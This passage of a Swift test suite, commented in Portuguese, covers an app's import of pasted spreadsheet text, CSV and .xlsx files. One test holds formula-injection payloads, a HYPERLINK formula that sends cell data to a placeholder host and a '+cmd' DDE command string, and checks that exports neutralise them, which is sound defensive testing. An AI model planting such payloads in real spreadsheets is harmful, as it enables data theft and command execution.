import Foundation
import MuralBook
import Testing

@testable import MuralKit

private typealias Value = TableSnapshot.Value

private let brazil = Locale(identifier: "pt_BR")
private let unitedStates = Locale(identifier: "en_US")

private func day(_ year: Int, _ month: Int, _ day: Int, hour: Int = 0, minute: Int = 0) -> Value {
    let parts = DateComponents(year: year, month: month, day: day, hour: hour, minute: minute)
    return .date(TableSnapshot.calendar.date(from: parts)!)
}

/// O texto que o Excel põe na área de transferência ao copiar as células (linhas com retorno e avanço, sem os vazios do fim).
private let excelPasteboard: String =
    "Prova Buvard\tValor (R$)\tMeta\tData\tVariação\r\nJaneiro\t1.234,56\t1.000\t31/01/2026\t23,5%\r\n"
    + "Fevereiro\t2.345,60\t2.000\t28/02/2026\t17,3%\r\nMarço\t987,65\t1.500\t31/03/2026\t-34,2%\r\n"
    + "Abril\t\t1.500\t30/04/2026\t-100,0%\r\nMaio\t10.500,00\t0\t31/05/2026\t#DIV/0!\r\nTotal\t15.067,81\t6.000\t\t\r\n"
    + "Observação mesclada\t\t\t\t"
/// O do Numbers: só avanço de linha, a célula com erro vazia e duas linhas vazias no fim.
private let numbersPasteboard: String =
    excelPasteboard.replacing("\r\n", with: "\n").replacing("#DIV/0!", with: "") + "\n\t\t\t\t\n\t\t\t\t"

/// Texto copiado e CSV: o que vira número ou data, o que continua texto e o que não é tabela.
@Suite("Tabela: texto copiado e CSV")
struct TableTextTests {
    @Test("O CSV exportado guarda os valores inteiros e volta igual, nas duas convenções de número")
    func csvRoundTrip() throws {
        let day = try #require(TableText.date("2026-01-31", dayFirst: true))
        let hour = try #require(TableText.date("2026-01-31 14:30:05", dayFirst: true))
        let table = TableSnapshot(
            columns: [
                .init(name: "Item; nome"), .init(name: "Valor", kind: .number, format: .init(decimals: 1)),
                .init(name: "Parte", kind: .number, format: .init(style: .percent, decimals: 0)), .init(name: "Dia", kind: .date),
            ],
            rows: [
                [.text("Diz \"oi\", tchau"), .number(1234.5678), .number(0.12345), .date(day)],
                [.text("duas\nlinhas"), .number(-0.1), .empty, .date(hour)], [.text("ç"), .number(1.0 / 3), .number(1), .date(day)],
            ])
        for locale in [brazil, Locale(identifier: "en_US")] {
            let csv = table.csv(locale: locale)
            #expect(csv.contains(locale == brazil ? "1234,5678;12,345%;2026-01-31\r\n" : "1234.5678,12.345%,2026-01-31\r\n"))
            let back = try TableText.table(fromCSV: Data(csv.utf8), locale: locale).table
            #expect(back.columns.map(\.name) == table.columns.map(\.name))
            for (row, original) in zip(back.rows, table.rows) {
                for (value, expected) in zip(row, original) {
                    if let number = value.number, let wanted = expected.number {
                        #expect(abs(number - wanted) < 1e-15)
                    } else {
                        #expect(value == expected)
                    }
                }
            }
        }
    }

    @Test("Uma coluna só com vírgula decimal volta igual, com e sem nome, e o arquivo de outro programa também")
    func singleDecimalColumn() throws {
        for name in ["Valor", ""] {
            let table = TableSnapshot(
                columns: [.init(name: name, kind: .number, format: .init(decimals: 1))],
                rows: [[.number(1.5)], [.number(2.5)], [.number(3)]])
            let back = try TableText.table(fromCSV: Data(table.csv(locale: brazil).utf8), locale: brazil).table
            #expect(back.columns.map(\.name) == [name] && back.rows == table.rows, "\(name)")
        }
        let bare = Data("Valor\n1,5\n2,5\n".utf8)
        #expect(try TableText.table(fromCSV: bare, locale: brazil).table.rows == [[.number(1.5)], [.number(2.5)]])
        // Num Mac de ponto decimal, a vírgula continua a separar.
        #expect(try TableText.table(fromCSV: bare, locale: unitedStates).table.columns.count == 2)
        #expect(try TableText.table(fromCSV: Data("A,B\n1,5\n2,5\n".utf8), locale: brazil).table.columns.count == 2)
    }

    @Test("Texto que a planilha executaria sai inerte no CSV e na cópia, volta igual, e o que não é fórmula não muda")
    func formulasAreInert() throws {
        let link = "=HYPERLINK(\"https://a.test?x=\"&A1,\"ver\")"
        let texts = [
            link, "=1+1", "@SUM(A1:A2)", "+cmd|' /C calc'!A0", "+1+LOG10(A1)", "'=A1", "''=A1", "-5 °C (máx)", "-5 °C",
            "+55 (11) 99999-0000", "@fulana", "'aspas'", "-",
        ]
        let table = TableSnapshot(
            columns: [.init(name: "=NOW()"), .init(name: "N", kind: .number)], rows: texts.map { [.text($0), .number(-5)] })
        let csv = table.csv(locale: brazil)
        #expect(csv.hasPrefix("'=NOW();N\r\n") && csv.contains("'=1+1;-5\r\n") && csv.contains("'@SUM(A1:A2);") && csv.contains("'+cmd|"))
        #expect(csv.contains("\r\n-5 °C;-5\r\n") && csv.contains("\r\n+55 (11) 99999-0000;") && csv.contains("\r\n@fulana;"))
        let back = try TableText.table(fromCSV: Data(csv.utf8), locale: brazil).table
        #expect(back.columns.map(\.name) == ["=NOW()", "N"] && back.rows == table.rows)
        #expect(try #require(TableText.pasted(table.tabSeparated(locale: brazil), locale: brazil)).table.rows == table.rows)
    }

    @Test("Texto comprido na primeira linha não vira título, nada se perde e a tabela cabe no mural")
    func longFirstLine() throws {
        let paragraph = String(repeating: "a", count: 1_001)
        let read = try TableText.table(fromCSV: Data("\(paragraph);\nMês;Valor\nJan;1\n".utf8), locale: brazil)
        #expect(read.title == nil && read.table.isValid)
        #expect(read.table.columns.first?.name == paragraph || read.table.rows.first?.first == .text(paragraph))
        let huge = String(repeating: "b", count: TableSnapshot.maximumTextCharacters + 1)
        let header = try TableText.table(fromCSV: Data("\(huge);Valor\nJan;1\n".utf8), locale: brazil).table
        #expect(header.isValid && header.rows.count == 2)
    }

    @Test("Em Markdown a tabela fica alinhada, com as barras escapadas e os números à direita; o que não cabe inteiro segue texto")
    func markdown() throws {
        let text = try #require(TableText.markdown(ofPasted: "Mês\tValor\nJaneiro\t1.234,56\na|b\t2,5", locale: brazil))
        #expect(
            text == """
                | Mês     |    Valor |
                | ------- | -------: |
                | Janeiro | 1.234,56 |
                | a\\|b    |      2,5 |
                """)
        #expect(TableText.markdown(ofPasted: "uma frase\tsolta", locale: brazil) == nil)
        let long = (0..<3_000).map { "\($0)\t1" }.joined(separator: "\n")
        #expect(TableText.markdown(ofPasted: long, locale: brazil) == nil)
    }

    @Test("CSV estranho não derruba o app, não troca valores nem junta linhas em silêncio")
    func oddFiles() throws {
        func rows(_ text: String, _ locale: Locale? = nil) throws -> [[TableSnapshot.Value]] {
            try TableText.table(fromCSV: Data(text.utf8), locale: locale ?? brazil).table.rows
        }
        #expect(try rows("A,B\n1,1e-9223372036854775808") == [[.number(1), .text("1e-9223372036854775808")]])
        #expect(try rows("Item;Valor\nA;1.234e-5\nB;2.500e+3") == [[.text("A"), .number(1.234e-5)], [.text("B"), .number(2_500)]])
        let february = try #require(TableText.date("2026-02-05", dayFirst: true))
        #expect(try rows("Item, Date\nA, 01/31/2026\nB, 02/05/2026")[1] == [.text("B"), .date(february)])
        #expect(try rows("SEP=10,OUT=20\n1,2") == [[.number(1), .number(2)]])
        #expect(try rows("sep=;\nA;B\n1;2") == [[.number(1), .number(2)]])
        // Uma célula com HTML, cheia de ";", não faz dele o separador do arquivo.
        let html = String(repeating: "&nbsp;", count: 1_200)
        #expect(try rows("Nome,Descrição\nA,\"\(html)\"\nB,curta") == [[.text("A"), .text(html)], [.text("B"), .text("curta")]])
        let quoted = try TableText.table(
            fromCSV: Data(("w,x,y,z\n" + String(repeating: "\"A;B\",1,2,3\n", count: 5_462)).utf8), locale: brazil)
        #expect(quoted.table.columns.count == 4 && quoted.table.rows.count == 2_000 && quoted.omittedRows == 3_462)
        for separator in [",", ";", "\t"] {
            #expect(throws: TableImportError.tooLarge, "\(separator)") {
                try rows(Array(repeating: String(repeating: "1" + separator, count: 5_000), count: 3).joined(separator: "\n"))
            }
        }
    }

    @Test("Colagem maior que o cartão conta o que ficou de fora, e uma linha torta no fim ainda a desqualifica")
    func longPaste() {
        let lines = (0..<3_000).map { "\($0)\t1" }
        #expect(TableText.pasted(lines.joined(separator: "\n"), locale: brazil)?.omittedRows == 1_000)
        #expect(TableText.pasted((lines + ["solta"]).joined(separator: "\n"), locale: brazil) == nil)
    }

    @Test(
        "As células copiadas do Excel e do Numbers viram tabela com números, datas e porcentagens de verdade",
        arguments: [excelPasteboard, numbersPasteboard])
    func realPasteboards(_ text: String) throws {
        // O Mac pode estar em inglês: quem decide a vírgula e a ordem do dia são os próprios dados.
        let result = try #require(TableText.pasted(text, locale: unitedStates))
        let table = result.table
        #expect(table.columns.map(\.name) == ["Prova Buvard", "Valor (R$)", "Meta", "Data", "Variação"])
        #expect(table.columns.map(\.kind) == [.text, .number, .number, .date, .number])
        #expect(table.columns[1].format == .init(decimals: 2, usesGrouping: true))
        #expect(table.columns[4].format == .init(style: .percent, decimals: 1))
        #expect(table.rows.count == 7)
        #expect(table.rows[0] == [.text("Janeiro"), .number(1234.56), .number(1000), day(2026, 1, 31), .number(0.235)])
        #expect(table.rows[3] == [.text("Abril"), .empty, .number(1500), day(2026, 4, 30), .number(-1)])
        #expect(table.rows[4][4] == (text.contains("#DIV/0!") ? .text("#DIV/0!") : .empty))
        #expect(table.rows[6] == [.text("Observação mesclada"), .empty, .empty, .empty, .empty])
        #expect(result.title == nil && result.omittedRows == 0 && result.omittedColumns == 0)
        #expect(table.text(row: 0, column: 1, locale: brazil) == "1.234,56" && table.text(row: 2, column: 4, locale: brazil) == "-34,2%")
    }

    @Test(
        "Texto que não é tabela continua texto",
        arguments: [
            "Uma frase com\ttabulação solta", "Uma frase\te outra\nsem tabulação aqui", "\tif x {\n\t\treturn\n\t}", "\tum\n\tdois\n\ttrês",
            "nome\tvalor", "a\nb\nc", "", "\t\t\n\t\t", "a\tb\n\nc\td",
        ])
    func plainTextIsNotATable(_ text: String) {
        #expect(TableText.pasted(text, locale: brazil) == nil)
    }

    @Test("Célula copiada com quebra de linha e aspas dentro fica inteira; aspas que não fecham não engolem a tabela")
    func quotedCells() throws {
        let table = try #require(TableText.pasted("A\tB\n\"duas\nlinhas\"\t\"diz \"\"oi\"\"\"", locale: brazil)).table
        #expect(table.rows == [[.text("duas\nlinhas"), .text("diz \"oi\"")]])
        let open = try #require(TableText.pasted("Item\tMedida\n\"solta\t5\nx\t6", locale: brazil)).table
        #expect(open.rows == [[.text("\"solta"), .number(5)], [.text("x"), .number(6)]])
    }

    @Test("Número só é número quando o texto inteiro é um, no jeito decimal da tabela")
    func numbers() {
        func value(_ text: String, comma: Bool = true) -> Double? { TableText.number(text, decimalComma: comma)?.value }
        #expect(value("1.234,56") == 1234.56 && value("1,234.56", comma: false) == 1234.56)
        #expect(value("R$ 1.234,50") == 1234.5 && value("-R$ 5") == -5 && value("R$ -5") == -5 && value("(1.000,00)") == -1000)
        #expect(value("12,5 €") == 12.5 && value("1\u{202F}234,5") == 1234.5 && value("−3") == -3)
        #expect(value("17,3%") == 0.173 && value("1,5E+3") == 1500 && value("0,5") == 0.5 && value("0") == 0)
        for text in [
            "12.34", "1.2.3", "12 34", "1.234.56", "007", "1234567890123456", "3x", "#DIV/0!", "-", "R$", "%", "()", "1,", ",5", "+-1", "٣",
        ] {
            #expect(value(text) == nil, "\(text)")
        }
        #expect(TableText.number("US$ 3", decimalComma: false)?.format.currencyCode == "USD")
    }

    @Test("Data só com dia e mês possíveis; versão, telefone e hora não são datas")
    func dates() {
        func value(_ text: String, dayFirst: Bool = true) -> Value? { TableText.date(text, dayFirst: dayFirst).map { .date($0) } }
        #expect(value("31/01/2026") == day(2026, 1, 31) && value("01/31/2026", dayFirst: false) == day(2026, 1, 31))
        #expect(value("2026-01-31") == day(2026, 1, 31) && value("31.01.2026") == day(2026, 1, 31))
        #expect(value("5/3/26") == day(2026, 3, 5) && value("5/3/85") == day(1985, 3, 5))
        #expect(
            value("31/01/2026 14:30") == day(2026, 1, 31, hour: 14, minute: 30)
                && value("2026-01-31T14:30:00") == day(2026, 1, 31, hour: 14, minute: 30))
        for text in [
            "30/02/2026", "13/13/2026", "1.2.10", "10:30", "9999-0000", "1/2", "31/01/2026 25:00", "31/01/2026 às 10", "31-01/2026",
        ] {
            #expect(value(text) == nil, "\(text)")
        }
    }

    @Test("A ordem do dia e do mês sai da coluna que a prova; sem prova, do Mac")
    func dateOrder() throws {
        let american = try #require(TableText.pasted("Dia\tN\n01/02/2026\t1\n01/31/2026\t2", locale: brazil)).table
        #expect(american.rows.map(\.[0]) == [day(2026, 1, 2), day(2026, 1, 31)])
        let ambiguous = "Dia\tN\n01/02/2026\t1\n03/04/2026\t2"
        #expect(try #require(TableText.pasted(ambiguous, locale: brazil)).table.rows[0][0] == day(2026, 2, 1))
        #expect(try #require(TableText.pasted(ambiguous, locale: unitedStates)).table.rows[0][0] == day(2026, 1, 2))
    }

    @Test("Códigos com zeros à esquerda e coluna misturada ficam como texto, letra por letra")
    func codesAndMixedColumns() throws {
        let text = "CEP\tValor\tNota\n01310\tR$ 10,00\t8\n20040\t10%\tausente\n30110\tR$ 2,50\tdispensado"
        let table = try #require(TableText.pasted(text, locale: brazil)).table
        #expect(table.columns.map(\.kind) == [.text, .number, .text])
        #expect(table.rows.map(\.[0]) == [.text("01310"), .text("20040"), .text("30110")])
        #expect(table.rows.map(\.[1]) == [.number(10), .text("10%"), .number(2.5)])
        #expect(table.columns[1].format == .init(style: .currency, decimals: 2, currencyCode: "BRL"))
        #expect(table.rows.map(\.[2]) == [.text("8"), .text("ausente"), .text("dispensado")])
    }

    @Test("Cabeçalho: texto, ou anos ao lado de um rótulo; a tabela só de números fica sem nomes e não perde a primeira linha")
    func headers() throws {
        let years = try #require(TableText.pasted("Produto\t2024\t2025\nMesa\t10\t3\nCadeira\t2\t4", locale: brazil)).table
        #expect(years.columns.map(\.name) == ["Produto", "2024", "2025"] && years.rows.count == 2)
        let births = try #require(TableText.pasted("Ana\t1990\nBia\t1985\nCaio\t2001", locale: brazil)).table
        #expect(births.columns.map(\.name) == ["", ""] && births.rows.count == 3)
        let tasks = try #require(TableText.pasted("Comprar pão\t29/12/2026\nLigar\t\nPagar\t", locale: brazil)).table
        #expect(tasks.columns.map(\.name) == ["", ""] && tasks.rows.count == 3, "uma data sem nada embaixo não prova um título")
        let prices = try #require(TableText.pasted("Mesa\t2000\t1950\nCadeira\t500\t\nBanco\t300\t", locale: brazil)).table
        #expect(prices.columns.map(\.name) == ["", "", ""] && prices.rows.count == 3, "nem um número sem nada embaixo")
        let numbers = try #require(TableText.pasted("1\t2\n3\t4", locale: brazil)).table
        #expect(numbers.columns.map(\.name) == ["", ""] && numbers.rows == [[.number(1), .number(2)], [.number(3), .number(4)]])
    }

    @Test("Dinheiro e centavos entre 1900 e 2100 são valores, não anos: a primeira linha sem título fica, e o ano de cima nomeia a coluna")
    func moneyIsNotAYear() throws {
        for (first, second) in [("R$ 2000", "R$ 150"), ("2000,00", "150,00")] {
            let bills = try #require(TableText.pasted("Aluguel\t\(first)\nLuz\t\(second)", locale: brazil)).table
            #expect(bills.columns.map(\.name) == ["", ""], "\(first)")
            #expect(bills.rows == [[.text("Aluguel"), .number(2000)], [.text("Luz"), .number(150)]], "\(first)")
        }
        let wages = try #require(TableText.pasted("Cargo\t2025\nAuxiliar\tR$ 1950\nTécnico\tR$ 2050", locale: brazil)).table
        #expect(wages.columns.map(\.name) == ["Cargo", "2025"] && wages.rows.count == 2)
        let mixed = try #require(TableText.pasted("Aluguel\t2000\nLuz\t1950,00\nGás\t2020,00", locale: brazil)).table
        #expect(mixed.columns.map(\.name) == ["", ""] && mixed.rows.count == 3, "só os centavos de baixo não fazem do 2000 um ano")
    }

    @Test("O texto sozinho acima da tabela vira o título")
    func titleAboveTheTable() throws {
        let result = try TableText.table(fromCSV: Data("Vendas de 2026;;\n;;\nMês;Valor;\nJan;1,5;\n".utf8), locale: brazil)
        #expect(result.title == "Vendas de 2026")
        #expect(result.table.columns.map(\.name) == ["Mês", "Valor"] && result.table.rows == [[.text("Jan"), .number(1.5)]])
    }

    // MARK: Ver e copiar

    @Test("Ordenar a tela: números antes de textos, vazias no fim nas duas direções, empate na ordem da tabela")
    func lineOrder() {
        let table = TableSnapshot(
            columns: [.init(name: "A"), .init(name: "B")],
            rows: [
                [.empty, .number(0)], [.text("item 10"), .number(1)], [.number(3), .number(2)], [.text("Item 2"), .number(3)],
                [.number(3), .number(4)],
            ])
        func order(_ order: SortOrder) -> [Int] {
            table.lines.sorted(using: TableSnapshot.LineOrder(column: 0, order: order)).map(\.id)
        }
        #expect(order(.forward) == [2, 4, 3, 1, 0])
        #expect(order(.reverse) == [1, 3, 2, 4, 0])
        #expect(table.lines.map(\.id) == [0, 1, 2, 3, 4])
    }

    @Test("A tabela copiada volta igual ao ser colada; só as linhas marcadas saem sem os nomes das colunas")
    func copiedTable() throws {
        let table = try #require(TableText.pasted(excelPasteboard, locale: brazil)).table
        let copied = table.tabSeparated(locale: brazil)
        #expect(copied.hasPrefix("Prova Buvard\tValor (R$)\tMeta\tData\tVariação\nJaneiro\t1.234,56\t1.000\t31/01/2026\t23,5%\n"))
        #expect(try #require(TableText.pasted(copied, locale: brazil)).table == table)
        #expect(
            table.tabSeparated(rows: [5, 1], locale: brazil) == "Total\t15.067,81\t6.000\t\t\nFevereiro\t2.345,60\t2.000\t28/02/2026\t17,3%"
        )
        let quoted = TableSnapshot(columns: [.init(), .init()], rows: [[.text("a\tb"), .text("diz \"oi\"\nfim")]])
        #expect(quoted.tabSeparated() == "\"a\tb\"\t\"diz \"\"oi\"\"\nfim\"")
    }

    // MARK: CSV

    @Test("CSV: descobre o separador, a vírgula decimal e os acentos do Windows")
    func csvVariants() throws {
        let expected: [[Value]] = [[.text("Março"), .number(1234.5)], [.text("Maio, fim"), .number(2)]]
        let brazilian = "Mês;Valor\r\nMarço;1.234,5\r\nMaio, fim;2,0\r\n"
        let american = "Mês,Valor\nMarço,\"1,234.5\"\n\"Maio, fim\",2.0\n"
        let files: [(name: String, data: Data?)] = [
            ("ponto e vírgula", Data(brazilian.utf8)), ("vírgula", Data(american.utf8)),
            ("marca UTF-8", Data(("\u{FEFF}" + brazilian).utf8)),
            ("Windows", brazilian.data(using: .windowsCP1252)), ("UTF-16", brazilian.data(using: .utf16)),
            ("sep=", Data(("sep=;\r\n" + brazilian).utf8)),
            ("tabulação", Data(brazilian.replacing(";", with: "\t").utf8)),
        ]
        for (name, data) in files {
            let table = try TableText.table(fromCSV: #require(data), locale: unitedStates).table
            #expect(table.columns.map(\.name) == ["Mês", "Valor"], "\(name)")
            #expect(table.rows == expected, "\(name)")
        }
    }

    @Test("CSV só com milhares e \";\" lê 1.500 como mil e quinhentos, mesmo num Mac em inglês")
    func semicolonMeansDecimalComma() throws {
        let table = try TableText.table(fromCSV: Data("A;B\nx;1.500\n".utf8), locale: unitedStates).table
        #expect(table.rows == [[.text("x"), .number(1500)]])
    }

    @Test("Linhas de tamanhos diferentes não perdem célula, e o arquivo vazio é recusado")
    func unevenAndEmptyFiles() throws {
        let table = try TableText.table(fromCSV: Data("a,b\n1,2,3\n4\n".utf8), locale: unitedStates).table
        #expect(table.columns.map(\.name) == ["a", "b", ""])
        #expect(table.rows == [[.number(1), .number(2), .number(3)], [.number(4), .empty, .empty]])
        for text in ["", "\n\n", ";;\n;;"] {
            #expect(throws: TableImportError.empty) { try TableText.table(fromCSV: Data(text.utf8), locale: brazil) }
        }
    }

    @Test("Acima dos limites, diz quantas linhas e colunas ficaram de fora, e as que ficam são as primeiras")
    func omittedCounts() throws {
        var csv = (0..<53).map { "c\($0)" }.joined(separator: ",") + "\n"
        for row in 0..<2_345 { csv += (0..<53).map { "\(row * $0 % 97)" }.joined(separator: ",") + "\n" }
        let result = try TableText.table(fromCSV: Data(csv.utf8), locale: unitedStates)
        #expect(result.table.rows.count == 2_000 && result.table.columns.count == 50)
        #expect(result.omittedRows == 345 && result.omittedColumns == 3)
        #expect(result.table.columns.last?.name == "c49" && result.table.rows[1_999][1] == .number(Double(1_999 % 97)))
    }
}

/// Planilhas: os arquivos que o Excel e o Numbers gravaram e os estragados de propósito.
@Suite("Tabela: planilhas do Excel e do Numbers")
struct SpreadsheetFileTests {
    private func fixture(_ name: String) throws -> SpreadsheetFile {
        try SpreadsheetFile(url: #require(Bundle.module.url(forResource: name, withExtension: "xlsx", subdirectory: "Fixtures")))
    }

    /// Um `.xlsx` mínimo: uma planilha com as linhas dadas em XML.
    private func workbook(_ rows: String, properties: String = "", extra: [String: String] = [:]) throws -> Data {
        let folder = FileManager.default.temporaryDirectory.appendingPathComponent("MuralPlanilha-\(UUID().uuidString)")
        let destination = folder.appendingPathExtension("xlsx")
        defer {
            try? FileManager.default.removeItem(at: folder)
            try? FileManager.default.removeItem(at: destination)
        }
        let office = "http://schemas.openxmlformats.org/officeDocument/2006/relationships"
        var files = [
            "xl/workbook.xml": "<workbook xmlns:r=\"\(office)\">\(properties)<sheets><sheet name=\"P\" r:id=\"a\"/></sheets></workbook>",
            "xl/_rels/workbook.xml.rels":
                "<Relationships><Relationship Id=\"a\" Type=\"\(office)/worksheet\" Target=\"/xl/p.xml\"/>"
                + "<Relationship Id=\"b\" Type=\"\(office)/styles\" Target=\"styles.xml\"/>"
                + "<Relationship Id=\"c\" Type=\"\(office)/sharedStrings\" Target=\"./s.xml\"/></Relationships>",
            "xl/styles.xml": "<styleSheet/>", "xl/s.xml": "<sst/>", "xl/p.xml": "<worksheet><sheetData>\(rows)</sheetData></worksheet>",
        ]
        files.merge(extra) { $1 }
        for (path, content) in files {
            let url = folder.appendingPathComponent(path)
            try FileManager.default.createDirectory(at: url.deletingLastPathComponent(), withIntermediateDirectories: true)
            try Data(content.utf8).write(to: url)
        }
        try ZipArchive.writeStored(folder: folder, to: destination)
        return try Data(contentsOf: destination)
    }

    private func read(_ data: Data) throws -> TableImport {
        let file = try SpreadsheetFile(data: data)
        return try file.table(from: file.suggestedSheet, locale: brazil)
    }

    @Test("Número muito pequeno ou muito grande aparece em potência de dez, e a coluna segue de números, pronta para o gráfico")
    func extremeNumbers() throws {
        let rows = """
            <row r="1"><c r="A1" t="inlineStr"><is><t>Carga</t></is></c><c r="B1" t="inlineStr"><is><t>N</t></is></c></row>
            <row r="2"><c r="A2"><v>1.602176634E-19</v></c><c r="B2"><v>6.02214076E+23</v></c></row>
            <row r="3"><c r="A3"><v>-2.5E-7</v></c><c r="B3"><v>12</v></c></row>
            """
        let table = try read(workbook(rows)).table
        #expect(table.columns.map(\.kind) == [.number, .number])
        #expect(table.rows == [[.number(1.602176634e-19), .number(6.02214076e23)], [.number(-2.5e-7), .number(12)]])
        let shown = (0..<2).map { row in (0..<2).map { table.text(row: row, column: $0, locale: brazil) } }
        #expect(shown == [["1,602176634E-19", "6,02214076E23"], ["-2,5E-7", "12"]])
        #expect(TableSnapshot.text(.number(0), locale: brazil) == "0")
        #expect(TableSnapshot.text(.number(0.000_012_5), locale: brazil) == "0,0000125")
        #expect(TableSnapshot.text(.number(999_999_999_999_999), locale: brazil) == "999999999999999")
        #expect(
            TableSnapshot.text(.number(1e-9), format: .init(decimals: 2), locale: brazil) == "0,00",
            "com casas escolhidas na planilha, vale o que ela mostrava")

        // M6: exportação CSV em pt-BR e reimportação preservam tanto os valores extremos quanto o tipo .number.
        let exportedCSV = table.csv(locale: brazil)
        let reimported = try TableText.table(fromCSV: Data(exportedCSV.utf8), locale: brazil).table
        #expect(reimported.columns.map(\.kind) == [.number, .number])
        #expect(reimported.rows == table.rows)
    }

    @Test("Linhas ocultas duplicadas num XLSX malformado não deslocam nem descartam a linha visível seguinte")
    func duplicateHiddenRowsKeepFollowingVisibleRow() throws {
        let rows = """
            <row r="1"><c r="A1" t="inlineStr"><is><t>Nome</t></is></c><c r="B1" t="inlineStr"><is><t>Valor</t></is></c></row>
            <row r="2" hidden="1"><c r="A2" t="inlineStr"><is><t>Oculta</t></is></c><c r="B2"><v>99</v></c></row>
            <row r="2" hidden="1"><c r="A2" t="inlineStr"><is><t>Oculta</t></is></c><c r="B2"><v>99</v></c></row>
            <row r="3"><c r="A3" t="inlineStr"><is><t>Visível</t></is></c><c r="B3"><v>42</v></c></row>
            """
        let imported = try read(workbook(rows))
        #expect(imported.table.columns.map(\.name) == ["Nome", "Valor"])
        #expect(imported.table.rows == [[.text("Visível"), .number(42)]])
        #expect(imported.omittedRows == 0)
        #expect(imported.omittedHidden)
    }

    @Test("Planilha com dados apenas em linhas ou colunas ocultas informa allHidden em vez de vazia")
    func allHiddenSheetThrowsAllHidden() throws {
        let hiddenRow = """
            <row r="1" hidden="1"><c r="A1" t="inlineStr"><is><t>Segredo</t></is></c><c r="B1"><v>10</v></c></row>
            """
        #expect(throws: TableImportError.allHidden) { try read(workbook(hiddenRow)) }

        let hiddenColSheet = """
            <worksheet><cols><col min="1" max="1" hidden="1"/></cols><sheetData>\
            <row r="1"><c r="A1" t="inlineStr"><is><t>Segredo</t></is></c></row>\
            </sheetData></worksheet>
            """
        #expect(throws: TableImportError.allHidden) {
            try read(workbook("", extra: ["xl/p.xml": hiddenColSheet]))
        }
    }

    @Test("Linhas e colunas ocultas na planilha ficam de fora, sem deixar buraco, e o aviso diz")
    func hiddenRowsAndColumns() throws {
        let cell = { (reference: String, text: String) in "<c r=\"\(reference)\" t=\"inlineStr\"><is><t>\(text)</t></is></c>" }
        let row = { (number: Int, attributes: String) in
            "<row r=\"\(number)\"\(attributes)>\(cell("A\(number)", "a\(number)"))\(cell("B\(number)", "segredo"))\(cell("C\(number)", "c\(number)"))</row>"
        }
        let sheet = { (columns: String, hidden: String) in
            "<worksheet>\(columns)<sheetData>\(row(1, ""))\(row(2, hidden))\(row(3, ""))</sheetData></worksheet>"
        }
        let columns = "<cols><col min=\"2\" max=\"2\" hidden=\"1\"/><col min=\"-9\" max=\"99999999999999999999\"/></cols>"
        let read = try read(workbook("", extra: ["xl/p.xml": sheet(columns, " hidden=\"1\"")]))
        #expect(read.table.columns.map(\.name) == ["a1", "c1"] && read.table.rows == [[.text("a3"), .text("c3")]])
        #expect(read.omissionNotice == "As linhas e colunas ocultas na planilha ficaram de fora.")
        let visible = try self.read(workbook("", extra: ["xl/p.xml": sheet("", " hidden=\"0\"")]))
        #expect(visible.table.rows.count == 2 && visible.table.columns.count == 3 && visible.omissionNotice == nil)
    }

    @Test("O arquivo gravado pelo Excel: valores inteiros, datas, porcentagem, erro, célula vazia, mesclada e planilha oculta")
    func excelFile() throws {
        let file = try fixture("excel")
        #expect(file.sheets.map(\.name) == ["Vendas", "Oculta", "Outra"] && file.sheets.map(\.isHidden) == [false, true, false])
        #expect(file.suggestedSheet.name == "Vendas")
        let result = try file.table(from: file.suggestedSheet, locale: brazil)
        let table = result.table
        #expect(table.columns.map(\.name) == ["Prova Buvard", "Valor (R$)", "Meta", "Data", "Variação"])
        #expect(table.columns.map(\.kind) == [.text, .number, .number, .date, .number])
        #expect(table.rows.count == 7)
        #expect(table.rows[0] == [.text("Janeiro"), .number(2000), .number(1000), day(2026, 1, 31), .number(1)])
        // A célula mostra "17,3%", mas o arquivo tem o valor inteiro.
        #expect(table.rows[1][4] == .number(0.17280000000000006) && table.text(row: 1, column: 4, locale: brazil) == "17,3%")
        #expect(table.rows[3][1] == .empty && table.rows[4][4] == .text("#DIV/0!"))
        #expect(table.rows[5] == [.text("Total"), .number(15833.25), .number(6000), .empty, .empty])
        #expect(table.rows[6] == [.text("Observação mesclada"), .empty, .empty, .empty, .empty])
        #expect(result.omittedRows == 0)
        let other = try file.table(from: file.sheets[2], locale: brazil).table
        #expect(other.columns.map(\.name) == ["Nome", "Nota"] && other.rows == [[.text("Ana"), .number(9.5)]])
    }

    @Test("O arquivo exportado pelo Numbers: abre na planilha certa, não no resumo da exportação, e o erro sem valor mostra a fórmula")
    func numbersFile() throws {
        let file = try fixture("numbers")
        #expect(file.suggestedSheet.name == "Vendas")
        #expect(file.sheets.map(\.name) == ["Vendas", "Oculta", "Outra"], "o resumo da exportação não é uma planilha da pessoa")
        let table = try file.table(from: file.suggestedSheet, locale: brazil).table
        #expect(table.columns.map(\.kind) == [.text, .number, .number, .date, .number] && table.rows.count == 7)
        #expect(table.rows[0] == [.text("Janeiro"), .number(1234.56), .number(1000), day(2026, 1, 31), .number(0.23456)])
        #expect(table.rows[4][4] == .text("=B6/C6-1"))
    }

    /// Um `.xlsx` com uma folha de índice na frente, cheia de ligações para as outras.
    private func workbookWithIndex(
        named name: String, sheets count: Int, hidesOthers: Bool = false, location: (Int) -> String
    ) throws -> Data {
        let office = "http://schemas.openxmlformats.org/officeDocument/2006/relationships"
        let all = [name] + (1...count).map { "Folha \($0)" }
        let row = { (text: String) in "<row><c t=\"inlineStr\"><is><t>\(text)</t></is></c><c t=\"inlineStr\"><is><t>x</t></is></c></row>" }
        var extra = [
            "xl/workbook.xml": "<workbook xmlns:r=\"\(office)\"><sheets>"
                + all.enumerated().map { "<sheet name=\"\($1)\" r:id=\"r\($0)\"\(hidesOthers && $0 > 0 ? " state=\"hidden\"" : "")/>" }
                .joined() + "</sheets></workbook>",
            "xl/_rels/workbook.xml.rels": "<Relationships>"
                + all.indices.map { "<Relationship Id=\"r\($0)\" Type=\"\(office)/worksheet\" Target=\"w\($0).xml\"/>" }.joined()
                + "</Relationships>",
        ]
        for index in all.indices {
            let links = index == 0 ? (1...count).map { "<hyperlink ref=\"D\($0)\" location=\"\(location($0))\"/>" }.joined() : ""
            extra["xl/w\(index).xml"] =
                "<worksheet><sheetData>\(row(all[index]))\(row("dado"))</sheetData><hyperlinks>\(links)</hyperlinks></worksheet>"
        }
        return try workbook("", extra: extra)
    }

    @Test(
        "O resumo do Numbers é reconhecido em qualquer idioma e com centenas de tabelas; o índice feito no Excel continua",
        arguments: [1, 300])
    func exportSummary(count: Int) throws {
        let numbers = try SpreadsheetFile(
            data: workbookWithIndex(named: "Resumo da exportação", sheets: count) { "'Folha \($0)'!R1C1" })
        #expect(numbers.sheets.count == count && numbers.suggestedSheet.name == "Folha 1")
